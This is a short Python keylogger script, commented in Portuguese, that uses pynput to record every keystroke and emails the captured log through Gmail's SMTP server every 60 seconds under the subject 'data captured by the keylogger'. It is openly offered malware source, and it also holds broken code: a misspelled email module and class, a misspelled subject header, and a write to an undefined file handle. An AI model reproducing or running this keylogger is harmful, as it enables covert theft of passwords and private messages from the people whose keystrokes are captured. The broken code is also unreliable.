from pynput import keyboard

import smtplib
from email.mine.text import MINEText
from threading import Timer

#CONFIGURAÇÃO DE E-MAIL
log = ""
EMAIL_ORIGEM = "teste@gmail.com"
EMAIL_DESTINO = "teste@gmail.com"
SENHA_EMAIL = "1234"

def enviar_email():
    global log
    if log:
        msg = MINEText(log)
        msg['SUSBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg["To"] =  EMAIL_DESTINO
        try: 
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)
    
        log = ""
    
    #Agendar o envio
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
       log+= key.char
    except AttributeError:
            if key == keyboard.Key.space:
                log +=" "
            elif key == keyboard.Key.enter:
                log +="\n"
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                log+="[<]"
            elif key == keyboard.Key.esc:
                log+=" [ESC] "    
            else:
                pass

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
